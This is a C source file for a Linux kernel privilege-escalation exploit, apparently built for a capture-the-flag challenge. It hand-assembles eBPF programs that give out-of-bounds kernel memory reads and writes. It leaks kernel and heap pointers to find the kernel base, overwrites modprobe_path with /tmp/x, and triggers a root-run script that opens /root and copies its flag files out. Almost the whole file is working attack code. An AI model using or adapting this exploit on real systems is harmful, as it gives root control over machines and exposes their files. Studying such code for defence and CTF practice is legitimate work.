#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

/* Known offset from vmlinux analysis */
#define MODPROBE_PATH_OFFSET 0x10be1e0

int main() {
    setbuf(stdout, NULL);
    printf("=== eBPF Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] Map fd: %d\n", mfd);

    /* Setup modprobe trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/flag* > /tmp/f' >> /tmp/x");
    system("echo 'chmod 777 /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scanning for ops ptr...\n");

    /* Scan NEGATIVE offsets to find bpf_map.ops pointer */
    /* bpf_map.ops is at offset 0 of bpf_map structure */
    /* value[] is somewhere after bpf_map in bpf_array */

    uint64_t ops_ptr = 0;
    int64_t ops_offset = 0;

    /* Typical bpf_array layout puts value at offset ~0x110-0x200 from start */
    for (int64_t off = -0x200; off <= -0x100; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;

        /* ops pointer should be in .rodata: 0xffffffff81c00000 - 0xffffffff81f00000 */
        if ((v >> 24) == 0xffffffff81 && ((v >> 20) & 0xf) >= 0xc) {
            ops_ptr = v;
            ops_offset = off;
            printf("[+] ops @ %ld: 0x%lx\n", off, v);
            break;
        }
    }

    /* Also scan positive offsets for any kernel text ptr */
    uint64_t kptr = 0;
    for (int64_t off = 0x100; off <= 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80) {
            kptr = v;
            printf("[+] K @ +0x%lx: 0x%lx\n", off, v);
            break;
        }
    }

    if (!ops_ptr && !kptr) {
        printf("[-] No kernel ptr found\n");
        return 1;
    }

    /* Calculate kernel base */
    uint64_t kbase;
    if (ops_ptr) {
        /* ops_ptr points to array_map_ops at offset ~0xc00260 from kbase */
        kbase = (ops_ptr - 0xc00260) & ~0x1fffffULL;
        printf("[*] kbase (from ops): 0x%lx\n", kbase);
    } else {
        /* Fallback: guess from leaked kptr */
        kbase = (kptr & ~0xffffffULL);
        printf("[*] kbase (guess): 0x%lx\n", kbase);
    }

    /* Get heap ptr to estimate our location */
    uint64_t heap_ptr = 0;
    for (int64_t off = -0x100; off <= 0x100; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 44) == 0xffff8 || (v >> 44) == 0xffff9) {
            heap_ptr = v;
            printf("[+] H @ %ld: 0x%lx\n", off, v);
            break;
        }
    }

    if (!heap_ptr) {
        printf("[-] No heap ptr, using estimate\n");
        heap_ptr = 0xffff900000000000ULL;
    }

    uint64_t map_val = heap_ptr & ~0xfffULL;
    printf("[*] map ~0x%lx\n", map_val);

    /* modprobe_path address */
    uint64_t mp_addr = kbase + MODPROBE_PATH_OFFSET;
    int64_t mp_off = (int64_t)(mp_addr - map_val);

    printf("[*] mp @ 0x%lx, off=0x%lx\n", mp_addr, mp_off);

    /* Try to read modprobe_path */
    uint64_t cur = arb_read(mp_off);
    char *c = (char*)&cur;
    printf("[*] cur: 0x%lx \"%.8s\"\n", cur, c);

    if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
        printf("[+] Found modprobe_path!\n");

        /* Overwrite with /tmp/x */
        uint64_t new_path = 0x0000782f706d742fULL;
        arb_write(mp_off, new_path);

        printf("[*] Triggering...\n");
        system("/tmp/pwn 2>/dev/null");
        sleep(1);

        printf("[*] Result:\n");
        system("cat /tmp/f 2>/dev/null");
        system("cat /root/flag* 2>/dev/null");
    } else {
        /* Try different kernel base alignments */
        printf("[*] Trying alt offsets...\n");
        uint64_t alts[] = {0, 0x200000, 0x400000, 0x600000, 0x800000, 0xa00000};
        for (int i = 0; i < 6; i++) {
            mp_addr = kbase + MODPROBE_PATH_OFFSET + alts[i];
            mp_off = (int64_t)(mp_addr - map_val);
            cur = arb_read(mp_off);
            c = (char*)&cur;
            if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                printf("[+] Found @ alt %d: %.8s\n", i, c);
                uint64_t new_path = 0x0000782f706d742fULL;
                arb_write(mp_off, new_path);
                system("/tmp/pwn 2>/dev/null");
                sleep(1);
                system("cat /tmp/f 2>/dev/null");
                break;
            }
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'No flag'");
    close(mfd);
    return 0;
}
